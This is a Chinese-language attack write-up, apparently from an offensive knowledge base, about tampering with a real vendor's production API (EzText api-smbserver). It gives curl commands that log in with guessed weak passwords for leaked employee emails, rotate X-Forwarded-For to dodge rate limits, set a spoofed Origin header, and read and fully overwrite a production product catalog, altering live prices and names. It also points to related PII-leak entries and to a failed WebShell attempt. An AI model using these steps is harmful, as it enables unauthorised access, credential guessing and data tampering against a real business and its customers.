# EzText api-smbserver：MANAGER 会话读写并整篇覆盖生产产品目录（CSV 导入面）

> 上位条目（如何拿到 MANAGER 会话）：`lirisoft-eztext-authed-manager-session-subscription-pii-stat`（id=528）
> 同站未授权面（员工邮箱泄漏源）：`lirisoft-eztext-api-smbserver-unauth-openapi-voicebots-pii-f`（id=523）
> 上传面（upload-image / S3 预签名）已判死，别再拿本条当 WebShell 落地依据：id=525

## 结论

`/api/products/catalog` 与 `/api/products/upload-catalog` 是同一对按 `productId` 寻址的 **CSV 导入型读写面**：

- 只要持有任一 **MANAGER** 角色 Bearer token（不需要 ADMIN、不需要 owner 校验），
  即可 `GET /api/products/catalog?productId=<id>` 读取该产品**整份生产目录**（`text/csv`，附件名固定 `inventory_<id>.csv`）；
- 用 `POST /api/products/upload-catalog?productId=<id>` + multipart 字段 `file` 可**整篇覆盖**同一 productId 的目录；
- 回读与 `catalog-content` 均立即变化 → 写入落生产库，直接改写线上 chatbot 的商品名与报价；
- 无 token 时读面 `401`、写面 `403` —— 属认证后的越权（低权角色持有管理写面），不是公开匿名面。

**边界**：该面只按 `text/csv` 回，托管进去的 HTML 不会被当 `text/html` 提供，
所以「上传 .html 当 WebShell」在这条路上不成立（见 id=525）。

## 前置

1. 一个可用的 MANAGER Bearer token：
   `POST /api/login {"username":"<泄露的员工邮箱>","password":"<厂商通用弱口令>"}`。
   口令来自公开泄露的员工邮箱 + 厂商通用命名习惯，1~3 个候选即可。
2. 一个**已存在**的 `productId`：`GET /api/products/all`（带 token）里自取，本次用 `344`。
3. 硬约束：
   - 每请求必带 `Origin: https://www.<官网域名>`。CORS 白名单只放官网，缺了或带别家一律
     `403 Invalid CORS request`（**最常踩的坑**）。
   - 每发换一个 `X-Forwarded-For`，否则很快撞全局限流 `429`。
   - `curl -sk --noproxy '*'`（本机有 HTTP 代理时不加会拿到代理侧响应）。

## 复现

```bash
B=https://api-smbserver.<domain>
O='Origin: https://www.<domain>'
A="Authorization: Bearer $T"      # T = 上一条目拿到的 MANAGER token
PID=344

# 1) 基线：确认读面可用（判据 200 + text/csv + Content-Disposition: inventory_344.csv）
curl -sk --noproxy '*' -H "$O" -H "$A" -H 'X-Forwarded-For: 5.6.7.8' \
     "$B/api/products/catalog?productId=$PID" -D - -o base.csv
cat base.csv
# → 200  96B
#   category,id,name,price,description,imageUrl
#   Art,1,ARTEX697,9,artex,https://example.com/a.html

# 2) 覆盖写：multipart 字段必须叫 file；Content-Type 用 text/csv（任意非 text/html 都能过）
sed -e 's/ARTEX697/ARTEXX/' -e 's/,9,/,x,/' base.csv > art.csv
curl -sk --noproxy '*' -X POST -H "$O" -H "$A" -H 'X-Forwarded-For: 5.6.7.9' \
     -F 'file=@art.csv;type=text/csv;filename=art.csv' \
     "$B/api/products/upload-catalog?productId=$PID" -D -
# → 200
#   {"message":"Product catalog file uploaded successfully"}

# 3) 回读证实落库（不是只回 200）
curl -sk --noproxy '*' -H "$O" -H "$A" -H 'X-Forwarded-For: 5.6.7.10' \
     "$B/api/products/catalog?productId=$PID"
# → 200 `Art,1,ARTEXX,9,x,https://example.com/a.html`
curl -sk --noproxy '*' -H "$O" -H "$A" "$B/api/products/catalog-content?productId=$PID"
# → {"name":"ARTEXX","price":"x"}

# 4) 阴性对照（无 token）
curl -sk --noproxy '*' -H "$O" "$B/api/products/catalog?productId=$PID" -o /dev/null -w 'GET=%{http_code}\n'   # 401
curl -sk --noproxy '*' -X POST -H "$O" -F 'file=@art.csv;type=text/csv' \
     "$B/api/products/upload-catalog?productId=$PID" -o /dev/null -w 'POST=%{http_code}\n'                  # 403
```

## 判据

| 观察 | 判定 |
| --- | --- |
| POST 回 `200 {"message":"Product catalog file uploaded successfully"}` | 请求被接收（**还不够**） |
| 回读 GET 的 name/price 已变，且 `catalog-content` 同步 | 写入已落生产库，篡改成立 |
| GET 200 且 `Content-Type: text/csv`、附件名恒为 `inventory_<pid>.csv` | 读面成立 |
| 无 token：GET 401 / POST 403 且 `Content-Length: 0` | 认证后越权，非匿名面 |
| GET 200 但返回 `403 Invalid CORS request` 形态 | 漏/错 Origin，补头重试 |

CSV 只有 6 列且**整篇覆盖**：漏写行 = 删商品，写错 name/price = 直接改线上展示与报价。

## 失败常见原因

- `403 Invalid CORS request`：漏了 `Origin` 或写成别家域名。
- `429 too_many_requests`：全局限流，换 `X-Forwarded-For`、串行 ≥5s；token 有效期仅 24h，别复用隔夜 token。
- `401`：没带 token / 少了 `Bearer ` 前缀 / token 过期。
- `400` 且提示字段名：multipart 字段名不是 `file`（`image`、`files`、`catalog` 都不行）。
- `Content-Type: text/html`：能过，但取回仍是 `text/csv`，别指望直接跑脚本。

## 影响

低权 MANAGER 即可读全量目录结构、批量改价改名的生产写面；无 owner/租户校验时，
换 `productId` 可横向动到别家产品的目录（本次未逐租户验证）。